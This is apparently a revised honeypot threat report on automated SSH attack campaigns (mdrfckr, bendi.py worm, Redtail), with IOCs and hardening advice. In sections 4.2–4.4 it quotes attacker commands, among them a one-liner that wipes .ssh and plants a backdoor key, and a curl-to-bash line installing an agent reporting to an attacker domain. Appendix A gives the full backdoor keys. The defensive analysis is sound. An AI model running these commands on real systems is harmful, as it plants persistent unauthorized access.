# What Attacks an Open SSH Server?

**Threat report HTI-2026-001, version 2** · Seif Allah Nazmy · First published 6 June 2026, revised 27 December 2026 · TLP:CLEAR (free to share)

## 1. Summary

I put a fake Linux server on the internet, let attackers log in, and recorded what they did. This kind of decoy is called a honeypot.

In 13 days it logged **698,309 events** from **2,685 IP addresses**. The first malware arrived less than six minutes after the first connection. Most of the traffic came from a few automated campaigns:

| Campaign | What it does | IPs | Sessions | Share of events |
|---|---|---:|---:|---:|
| Go brute-forcer | Guesses root passwords at very high speed | 4 | 51,951 | 59.5% |
| mdrfckr | Plants an SSH key so it can come back later | 1,354 | 18,541 | 21.2% |
| bendi.py worm | Copies itself between servers and installs a remote agent | 34 | 2,274 | 2.4% |
| Redtail | Uploads a cryptominer and plants its own SSH key | 2 | 60 | 0.1% |
| 10Gbins dropper | Downloads malware for several processor types | 1 | 1 | under 0.1% |
| Not classified | Everything else | 2,093 | 22,752 | 16.8% |

No IP address appeared in more than one campaign.

**Three findings matter most:**

1. **Changing the password does not remove these attackers.** mdrfckr and Redtail both plant an SSH key, which keeps working after a password change.
2. **The worm came only from Oracle Cloud.** All 34 of its IPs belong to Oracle, and so did my server.
3. **Volume is not danger.** Two IPs made 57.2% of all events but only guessed passwords. Redtail made 0.1%, but brought a cryptominer and a backdoor key.

**What to do:** turn off SSH password login, check `authorized_keys` on every server, and alert when that file changes. Section 7 has the details.

## 2. How the data was collected

The honeypot ran [Cowrie](https://github.com/cowrie/cowrie), which imitates an SSH server, on an Oracle Cloud machine in Frankfurt. Attackers see a normal shell, but their commands never run on a real system.

| Item | Value |
|---|---|
| Log analysed | 13 May 16:21 to 26 May 14:13, 2026 (UTC) |
| Events | 698,309 |
| Sessions | 95,579 |
| Login attempts | 93,987 (69,604 accepted, 24,383 failed) |
| Commands | 70,697, in 60,826 sessions |
| Files uploaded | 659 |

**An "event" is one log line, not one attack.** A single visit usually creates several.

**"Accepted" does not mean the password was good.** This honeypot let in almost any root password on purpose. The brute-forcer tried 21,386 different passwords and nearly all were accepted.

### The longer collection

The honeypot kept running until 3 June. The full 21 days were loaded into a Wazuh dashboard, which showed 939,329 events. The log files for the last eight days were not kept, so only the totals in this screenshot remain. **Unless stated otherwise, the numbers in this report come from the 13-day log.**

![Wazuh dashboard showing 939,329 events over the full collection](wazuh-all-events.png)

### How sessions were grouped

A session joins a campaign only if it contains specific evidence: a planted key, a file name, a known password or a client fingerprint. Country is never used. Anything without clear evidence stays "not classified". The exact rules are in `analysis/campaigns.py`.

## 3. The overall picture

![Events per day](attack-timeline-daily.png)

25 May stands out with 429,301 events. Two IPs caused 93.1% of that day; section 4.1 covers them. On the other full days the honeypot logged between 9,245 and 42,921 events.

### Where the traffic came from

| Country | IPs | Share | | Network | IPs | Share |
|---|---:|---:|---|---|---:|---:|
| China | 629 | 23.4% | | Beijing Volcano Engine | 181 | 6.7% |
| United States | 605 | 22.5% | | Google | 163 | 6.1% |
| Hong Kong | 129 | 4.8% | | Tencent | 127 | 4.7% |
| Singapore | 127 | 4.7% | | DigitalOcean | 93 | 3.5% |
| Germany | 116 | 4.3% | | Baidu | 92 | 3.4% |

The IPs map to 97 countries. **This shows where the machines are, not who controls them.** The top networks are all cloud providers, so much of this traffic comes from rented or hacked servers.

![Map of the 500 busiest source IPs](attacker-map.png)

### Passwords

Attackers tried 28,529 different passwords and 2,125 usernames. The username was `root` in 69,833 of 93,987 attempts.

**78.9% of the passwords appear in RockYou**, a well-known list of leaked passwords. The most-used ones mostly do not, because they belong to specific campaigns:

| Password | Attempts | Who uses it |
|---|---:|---|
| `345gs5662d34` | 6,146 | mdrfckr |
| `3245gs5662d34` | 6,122 | mdrfckr |
| `123456` | 1,794 | Many attackers |
| `LeitboGi0ro` | 1,037 | Mainly the bendi.py worm |
| `123@@@` | 737 | Mainly the bendi.py worm |
| `smo@@kkklss` | 534 | The bendi.py worm |

## 4. The campaigns

### 4.1 Go brute-forcer: loud but shallow

On 25 May, two IPs opened 49,948 sessions in under ten hours: `102.113.245.130` (Mauritius) and `202.29.70.1` (Thailand). At the peak, the honeypot logged 47,246 events in one hour.

Each session did the same thing: log in as root with a new password, run `echo -e "\x6F\x6B"`, and leave. That command prints "ok", which tells the tool that the login gave it a working shell. Nothing was installed.

Two more IPs, `120.55.127.179` and `129.211.8.154`, used the same tool at a lower rate. All four share one client fingerprint (HASSH `01ca35584ad5a1b66cf6a9846b5b2821`) that no other IP had.

This looks like the first half of a two-step operation: find working passwords now, use them later. The log does not show the second half.

### 4.2 mdrfckr: the backdoor key

This was the most widespread campaign. **1,342 IPs planted the same SSH key 6,273 times.** The key's comment is the word `mdrfckr`.

It happens in two commands:

```
cd ~; chattr -ia .ssh; lockr -ia .ssh
cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAA...oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh
```

The first unlocks the `.ssh` folder. The second deletes it, **including the owner's own keys**, and leaves only the attacker's key.

**Most sessions stop there.** Of the 6,273 injections, 6,173 ran only these two commands. About 100 went on to inspect the hardware, change the root password to a random one, stop other malware and clear `/etc/hosts.deny`.

**A follow-up check.** Typically about 2.2 seconds after planting the key, the same IP opens a new session and tries `345gs5662d34` as both username and password. Another session tries root with `3245gs5662d34`. Of the 1,304 IPs that used the first pair, 1,296 also planted the key.

My reading is that this is a honeypot test: a real server should reject both logins, so accepting one gives the trap away. The log proves the pattern, not the reason for it.

**Tooling.** Every injection came from a libssh client, mostly `SSH-2.0-libssh_0.9.6`. None came from a Go client.

**Who is behind it?** Version 1 of this report cited Kaspersky, which links this key to a group called Outlaw or Dota. I did not re-check that source for this revision, and my data cannot confirm it.

### 4.3 bendi.py: a worm inside Oracle Cloud

This attacker logs in with one of a few fixed passwords, uploads a Python script called `bendi.py`, runs it and deletes it. It then installs **Komari**, a legitimate server-monitoring tool, set to report to the attacker's address:

```
python3 /tmp/bendi.py
rm /tmp/bendi.py
bash <(curl -sL https://raw.githubusercontent.com/komari-monitor/.../install.sh) -e https://sexy.pp.ua ...
```

All of this happened in the same 290 sessions, from 24 IPs. Another 10 IPs used the worm's passwords without running the script. **All 34 are Oracle Cloud addresses.**

The script explains why. My analysis of the captured copies found that it scans Oracle Cloud's address ranges, logs in with `LeitboGi0ro` or `123@@@`, and copies itself to each new server. It uses `sou.pp.ua` to track finished targets and Telegram to notify its operator.

So the IPs attacking me were probably victims themselves: Oracle customers whose servers had already been infected.

Using a legitimate agent also makes this harder to spot, because antivirus tools have little reason to flag Komari.

### 4.4 Redtail: small and serious

Redtail was the first malware to arrive, at 16:26 on 13 May, and it kept returning until 26 May. Two IPs, `130.12.180.51` and `213.209.159.158`, account for all 60 sessions.

Each session uploads six files: `clean.sh`, `setup.sh` and a miner built for four processor types. In most sessions it then:

1. runs `clean.sh`, which removes competing miners;
2. runs `setup.sh`, which picks the right miner and starts it;
3. replaces `authorized_keys` with its own key, labelled `rsa-key-20230629`;
4. locks that file with `chattr +ai` so it is harder to remove.

In seven sessions it skipped `clean.sh`. The SANS Internet Storm Center has described the same six-file pattern on other honeypots ([diary 31568](https://isc.sans.edu/diary/31568), [diary 32312](https://isc.sans.edu/diary/32312)).

### 4.5 10Gbins dropper

At 06:24 on 24 May, `176.65.139.213` logged in as `root` with the password `123` and ran a script from `45.81.234.64`. The script fetched files named after processor types: `mips`, `mipsel`, `sh4`, `x86` and `armv6l`. All ten downloads finished within a second.

This style is common in malware that targets routers and cameras, such as Mirai and Gafgyt. I did not confirm the family. In June, 15 of 91 VirusTotal vendors flagged the download server as malicious.

![VirusTotal result for 45.81.234.64](virustotal-45.81.234.64.png)

### 4.6 Smaller things worth knowing

- **Proxy attempts:** 25 IPs tried to route traffic through the server, mostly to `google.com`, probably to test whether it worked as a proxy.
- **Telegram and SMS hunting:** seven sessions searched for Telegram Desktop data, modems and SMS tools.
- **Broken uploads:** nine IPs uploaded a file called `sshd`. Four of those files were empty. The other five all had different hashes. The uploads ended roughly five minutes into each session, so these are probably partial copies.

## 5. Techniques used (MITRE ATT&CK)

| Technique | ID | Example from the log | Events |
|---|---|---|---:|
| Unix Shell | T1059.004 | Any command after login | 70,697 |
| Valid Accounts | T1078 | Accepted logins | 69,604 |
| Brute Force | T1110 | Failed logins | 24,383 |
| File Permissions Modification | T1222.002 | `chattr -ia .ssh` | 6,381 |
| SSH Authorized Keys | T1098.004 | mdrfckr and Redtail keys | 6,333 |
| System Information Discovery | T1082 | `uname`, `/proc/cpuinfo` | 3,243 |
| Ingress Tool Transfer | T1105 | Uploads, `curl`, `wget` | 964 |
| Proxy | T1090 | Tunnel requests | 492 |
| File Deletion | T1070.004 | `rm /tmp/bendi.py` | 350 |
| Account Manipulation | T1098 | `chpasswd` | 100 |
| Impair Defenses | T1562 | Clearing `/etc/hosts.deny` | 98 |

One event can count for more than one technique. Redtail's mining (T1496) is not listed because a miner cannot run on a honeypot.

## 6. Indicators of compromise

Finding any of these on a real server deserves an immediate look.

| Type | Value | Campaign |
|---|---|---|
| SSH key comment | `mdrfckr` | mdrfckr |
| SSH key comment | `rsa-key-20230629` (a default-style name: compare the full key in Appendix A) | Redtail |
| Login name | `345gs5662d34` | mdrfckr |
| Password | `3245gs5662d34` | mdrfckr |
| Password | `LeitboGi0ro`, `smo@@kkklss` | bendi.py |
| File | `/tmp/bendi.py` | bendi.py |
| Domain | `sexy.pp.ua`, `sou.pp.ua` | bendi.py |
| File name | `redtail.x86_64`, `.i686`, `.arm7`, `.arm8` | Redtail |
| IP | `130.12.180.51`, `213.209.159.158` | Redtail |
| IP | `45.81.234.64` | 10Gbins download server |
| IP and port | `47.86.190.58:60135` | Unclassified download server |
| HASSH | `01ca35584ad5a1b66cf6a9846b5b2821` | Go brute-forcer |

Full lists are in this folder: `campaign-ips.csv`, `ioc-ips.csv`, `ioc-urls.csv` and `ioc-hashes.csv`.

**Before you block anything:** these IPs date from May 2026 and may have new owners. Many probably belong to victims. Keys, file hashes and passwords are more reliable than IPs.

Reputation lists helped, but not where volume was highest. AbuseIPDB rated 99 of the 100 busiest IPs as malicious (score 50 or more). The exception was the busiest of all, `102.113.245.130`, which scored 15.

## 7. What to do

**1. Turn off password login.** Every campaign here got in with a password. In `/etc/ssh/sshd_config`:

```
PasswordAuthentication no
KbdInteractiveAuthentication no
```

Test key login in a second window before you close the first.

**2. Check `authorized_keys` on every server.** Look for keys you do not recognise:

```
sudo grep -rE "mdrfckr|rsa-key-20230629" /root/.ssh /home/*/.ssh
```

If you find one, treat the server as compromised and rebuild it. Removing the key is not enough.

**3. Alert when `authorized_keys` changes.** This catches both backdoor campaigns, and future ones with different keys.

**4. Limit who can reach SSH.** Use a firewall rule or a VPN. If SSH must stay public, add rate limiting such as fail2ban. It slows a single loud IP, but not 1,342 quiet ones.

**5. Do not trust your cloud neighbours.** The worm spread from Oracle servers to Oracle servers. Do not open SSH to your provider's whole address range.

**Wazuh users:** `siem/rules/` contains 21 rules for these behaviours. All 25 test cases pass on Wazuh 4.9.0. A simulated attack also raised live alerts through a real Cowrie and Wazuh agent. The rules were written after the collection, so they have not yet faced real attackers.

## 8. Limits of this report

- **One server, 13 days.** Another provider or region would see a different mix.
- **It is a decoy.** It shows what attackers tried, not what would have worked on a real server. Some may have noticed and left.
- **16.8% of events are not classified.** Several smaller campaigns could be hidden there.
- **The captured files were not re-examined for this version.** The description of what the bendi.py script does comes from my June analysis notes. Session behaviour was re-checked against the log.
- **Location data is approximate.** It uses the December 2026 DB-IP database, and some addresses may have moved since May.

---

## Appendix A: Backdoor keys

mdrfckr:

```
ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr
```

Redtail:

```
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQCqHrvnL6l7rT/mt1AdgdY9tC1GPK216q0q/7neNVqm7AgvfJIM3ZKniGC3S5x6KOEApk+83GM4IKjCPfq007SvT07qh9AscVxegv66I5yuZTEaDAG6cPXxg3/0oXHTOTvxelgbRrMzfU5SEDAEi8+ByKMefE+pDVALgSTBYhol96hu1GthAMtPAFahqxrvaRR4nL4ijxOsmSLREoAb1lxiX7yvoYLT45/1c5dJdrJrQ60uKyieQ6FieWpO2xF6tzfdmHbiVdSmdw0BiCRwe+fuknZYQxIC1owAj2p5bc+nzVTi3mtBEk9rGpgBnJ1hcEUslEf/zevIcX8+6H7kUMRr rsa-key-20230629
```

## Appendix B: Captured files

Cowrie saved 42 complete files over the full collection. **Not all are malware:** the set includes an empty file, a single newline, the mdrfckr public key and a web error page.

24 of them appear in the 13-day log. They are listed in `ioc-hashes.csv` with their names and how they arrived. The main ones:

| SHA-256 (start) | File | Times |
|---|---|---:|
| `00b374d5249b` | `bendi.py` | 219 |
| `c7cdaa97f08a` | `bendi.py` | 53 |
| `64b8416c418c` | `bendi.py` | 18 |
| `d46555af1173` | Redtail `clean.sh` | 60 |
| `783adb7ad6b1` | Redtail `setup.sh` | 60 |
| `59c29436755b` | `redtail.x86_64` | 60 |
| `048e374baac3` | `redtail.i686` | 60 |
| `dbb7ebb960dc` | `redtail.arm8` | 60 |
| `3625d0688969` | `redtail.arm7` | 60 |
| `6a51fd1a8e7c` | `10Gbins.sh` | 1 |

The other 18 do not appear in the 13-day log, so I cannot say how they arrived:

```
0029c449ebfb124513326af650dad34a38140de6ee99b180175c7fbc56e487d3
062ba629c7b2b914b289c8da0573c179fe86f2cb1f70a31f9a1400d563c3042a
0a2a7ec72a49541af8fd01e83438d96bba568c816ae1f123056a4e959d120425
185af45f10ba68b97d7a6e3ccebd55bf7cb457f905a00eb39485a054d128182c
306f0c79ad9ee76e996556f909306fda5704b456d670aa9daeb54760b4b5e4f6
45bff40a22d87575c6dd47fb5a1cdade428c08771f50c357ac9001f3f6f1279a
535760e630fb32e12ae10359225e219a98131afd47484bd64cd5c83b29940e29
61313b582ba8fa8ba6a819fd4a960d51e7c92324efe8c0f5294c651f26223753
678aaed50cc6993016653b501585bc4073a60c36c3301a1a45c5fa6c39cdceb3
74faac7a44a5ddf953e65e67d19f1a42dc3f24627b8cf8dd0f0e051ca6731b0d
768fa265ab49cb9a2486a04fd03c5ec31fe98111853387f8efd06396fb34af78
8b19f9f4ebe05047321d306bc3e5485b38fadd28b9dc5a78a522f2c80db7d17c
9f919c03bcf59a2112d374012505cbad5ae9d598b86b238c66d37ca301de7fcf
b1633346a694467b99d9596fe36d0cc88ff1f82f8e86f1c53d3218de1839a43e
bd968c72a082d26486ae6b26371f63ad7e61a304755537a0849233c1811ea94e
d2ef814448347cb299ec2aeb4dfc72856d4ee9abdcd0171ab5ef0bef2d7cf5f1
e59b9bc454ef9addbcbe3814f6de5c7a90e0a6221d1779d577da686e6875454c
fea14750843a3871842f948c54e0643fd95a0ab341be4474f119e23e8a2a4a05
```

According to my June notes, `45bff40a` is a Go program for flooding websites, with `51.75.118.169:20037` as its probable control server. Six others contain only a login such as `root:toor` or `root:raspberry`, which I confirmed by matching the hashes.

## Appendix C: What changed from version 1

Version 1 was published in June 2026. Re-checking it against the raw log showed several mistakes, corrected here:

| Version 1 said | The log shows |
|---|---|
| mdrfckr uses a new Go-based tool | All 6,273 injections came from libssh clients |
| The `\x6f\x6b` command is mdrfckr's | It is the only command the four Go brute-force IPs ran. The same text appears inside Redtail's install command, but never in mdrfckr sessions |
| `345gs5662d34` is a Mirai password | 1,296 of the 1,304 IPs using it planted the mdrfckr key |
| `mdrfckr` is used as a login name | It appears only as the key's comment |
| There were seven campaigns | Five. bendi.py and komari are one campaign, and the separate libssh "credential stuffing" was almost all mdrfckr |
| bendi.py is a cryptominer fetched with `wget` | It is a worm, uploaded over SFTP |
| Redtail could not be seen in the session logs | It appears in 60 sessions |
| `102.113.245.130` is in Nigeria | It is in Mauritius |
| 25 captured files were packed Mirai malware | No evidence for this. They are more likely incomplete uploads |
| 2,685 IPs were seen in 21 days | That count is for the 13-day log |

## Appendix D: Reproduce this report

```
python analysis/report_facts.py  -i <log>    # every number in this report
python analysis/campaigns.py     -i <log>    # campaign table
python analysis/mitre_mapping.py -i <log>    # section 5
python analysis/geo_analysis.py  -i <log>    # countries and networks
python siem/tests/test_rules.py              # Wazuh rules (needs Docker)
```

The raw log is not public because it contains real IP addresses and passwords. A 100-event anonymised sample is in `honeypot/sample-logs/`.

IP geolocation by [DB-IP](https://db-ip.com). IP reputation from [AbuseIPDB](https://www.abuseipdb.com) and [VirusTotal](https://www.virustotal.com), checked in May and June 2026.
